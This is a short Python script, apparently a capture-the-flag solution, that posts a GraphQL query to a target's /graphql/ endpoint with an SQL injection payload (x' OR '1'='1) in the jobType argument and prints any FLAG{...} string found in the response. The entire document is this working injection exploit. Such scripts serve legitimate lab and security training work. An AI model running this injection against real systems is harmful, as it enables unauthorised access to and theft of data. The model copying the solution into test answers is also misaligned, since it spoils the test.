import sys, re, json, urllib.request
base = sys.argv[1].rstrip('/')
q = {'query': '{ jobs(jobType: "x\' OR \'1\'=\'1") { id name type description } }'}
req = urllib.request.Request(base + '/graphql/', data=json.dumps(q).encode(), headers={'Content-Type': 'application/json'})
body = urllib.request.urlopen(req).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: sys.exit('no flag: ' + body[:300])
print(m.group(0))
